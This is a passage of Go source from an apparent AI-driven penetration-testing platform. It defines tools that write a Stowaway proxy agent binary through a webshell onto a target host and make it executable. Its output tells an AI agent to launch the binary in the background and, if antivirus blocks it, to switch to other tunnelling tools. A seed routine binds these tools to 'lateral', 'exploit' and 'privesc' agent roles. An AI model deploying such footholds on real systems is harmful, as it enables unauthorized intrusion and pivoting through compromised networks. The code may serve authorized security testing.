			"remote_path": strParam("目标主机上的保存路径（必填），如 /tmp/linux_x64_agent 或 C:/Temp/agent.exe"),
			"chmod":       stowawayBoolParam("可选：写入后执行 chmod +x <remote_path>（仅 Linux/Unix 目标），默认 false"),
		}, "session_id", "remote_path"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if err := stowawayRequireRunContext(ctx); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			var a struct {
				SessionID  int64  `json:"session_id"`
				Asset      string `json:"asset"`
				RemotePath string `json:"remote_path"`
				Chmod      bool   `json:"chmod"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("参数解析失败: " + err.Error()), nil
			}
			remotePath := strings.TrimSpace(a.RemotePath)
			if remotePath == "" {
				return actool.Errorf("remote_path 必填"), nil
			}
			if strings.ContainsAny(remotePath, "\r\n\x00") {
				return actool.Errorf("remote_path 不能包含换行或空字符"), nil
			}
			assetName := strings.TrimSpace(a.Asset)
			if assetName == "" {
				assetName = "linux_x64_agent"
			}
			asset, data, err := stowawayAssetByName(assetName)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			if asset.Role != "agent" {
				return actool.Errorf(fmt.Sprintf("%s 不是 Agent 资产；请使用 Agent 平台资产（见 stowaway_status 的 agent_assets）", assetName)), nil
			}
			_, sess, client, err := s.sessionClientForTool(ctx, a.SessionID)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			start := time.Now()
			var n int
			var writeErr error
			_ = wsSessionLocker().WithLock(ctx, sess.ID, func() error {
				cctx, cancel := context.WithTimeout(ctx, 120*time.Second)
				defer cancel()
				n, writeErr = webshell.WriteFile(cctx, client, remotePath, data, false)
				return writeErr
			})
			ms := time.Since(start).Milliseconds()
			if writeErr != nil {
				s.recordWebshellAudit(sess.ID, sess.TaskID, "agent", "stowaway:stage "+remotePath, writeErr.Error(), false, ms, 0)
				return actool.Errorf("写入 Stowaway Agent 失败: " + writeErr.Error()), nil
			}
			chmodOutput := ""
			if a.Chmod {
				var chmodErr error
				_ = wsSessionLocker().WithLock(ctx, sess.ID, func() error {
					cctx, cancel := context.WithTimeout(ctx, 20*time.Second)
					defer cancel()
					chmodOutput, chmodErr = client.Exec(cctx, "chmod +x "+stowawayPOSIXQuote(remotePath))
					return chmodErr
				})
				if chmodErr != nil {
					chmodOutput = "chmod 失败: " + chmodErr.Error()
				}
			}
			s.recordWebshellAudit(sess.ID, sess.TaskID, "agent", "stowaway:stage "+remotePath, fmt.Sprintf("asset=%s bytes=%d chmod=%v", asset.Name, n, a.Chmod), true, ms, 200)
			return jsonResult(map[string]any{
				"session_id": sess.ID, "asset": asset.Name, "asset_label": asset.Label,
				"remote_path": remotePath, "bytes": n, "chmod": a.Chmod, "chmod_output": chmodOutput,
				"next_step": "调用 session_exec(session_id=" + strconv.FormatInt(sess.ID, 10) + ", command=\"<hint.background_command>\") 执行已包含后台重定向的 background_command 启动 Agent（切勿前台直接运行）；随后 stowaway_status 确认节点上线与层级。",
				"notice":    "Agent 二进制已写入目标主机（目标内容为不可信环境）；请用 session_exec 执行 hint.background_command（已含后台重定向，避免阻塞 WebShell 导致超时断开；勿前台直接运行常驻 Agent）；若 Agent 被杀软拦截或无法运行，说明 Stowaway 不可用并回退 tunnel_deploy/suo5_deploy/reverse_proxy_deploy。",
			})
		})
}

// ---------------------------------------------------------------------------
// stowaway_teardown
// ---------------------------------------------------------------------------

func (s *Server) toolStowawayTeardown() actool.CoreTool {
	return wrTool("stowaway_teardown",
		"停止平台主机上的 Stowaway Admin 进程并释放当前 Stowaway 多级代理网络（节点图清空；目标主机上已运行的 Agent 进程不会自动终止，被动模式 Agent 可能仍在监听，清理阶段需通过 session_exec / stowaway_node action=exec 或目标 shell 停止）。结束搭建 Stowaway 代理或任务清理时调用。",
		objSchema(map[string]any{}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if err := stowawayRequireRunContext(ctx); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			mgr := s.stowaway()
			wasRunning := mgr.Running()
			if err := mgr.Stop(); err != nil {
				return actool.Errorf("停止 Stowaway Admin 失败: " + err.Error()), nil
			}
			st := mgr.Status(false)
			return jsonResult(map[string]any{
				"was_running": wasRunning,
				"data":        stowawayStatusMap(st),
				"notice":      "Stowaway Admin 已停止；如需重新搭建代理再次调用 stowaway_deploy。目标上的 Agent/临时文件请在清理阶段单独回收。",
			})
		})
}

// ---------------------------------------------------------------------------
// Seed
// ---------------------------------------------------------------------------

func (s *Server) seedStowawayTools() {
	if s == nil || s.m == nil || s.m.pg == nil {
		return
	}
	footholdSeedMu.Lock()
	defer footholdSeedMu.Unlock()
	const flag = "stowaway_tools_seed_v1"
	if v, _, _ := s.m.pg.GetSetting(flag); v == "true" {
		return
	}
	keys := s.existingAgentKeys([]string{
		"worker", "planner", "pentest", "auto", "mainagent", "lateral", "exploit", "privesc", "worker.intranet", "vuln_test",
	})
	agentsJSON, _ := json.Marshal(keys)
	for _, tool := range s.stowawayHostTools() {
		schema, _ := json.Marshal(tool.InputSchema())
		if err := s.m.pg.SeedTool(tool.Name(), tool.Description(), schema, agentsJSON); err != nil {
			continue
		}
		for _, k := range keys {
			_ = s.m.pg.AddAgentToToolBinding(k, []string{tool.Name()})
		}
	}
	_ = s.m.pg.SetSetting(flag, "true")
}
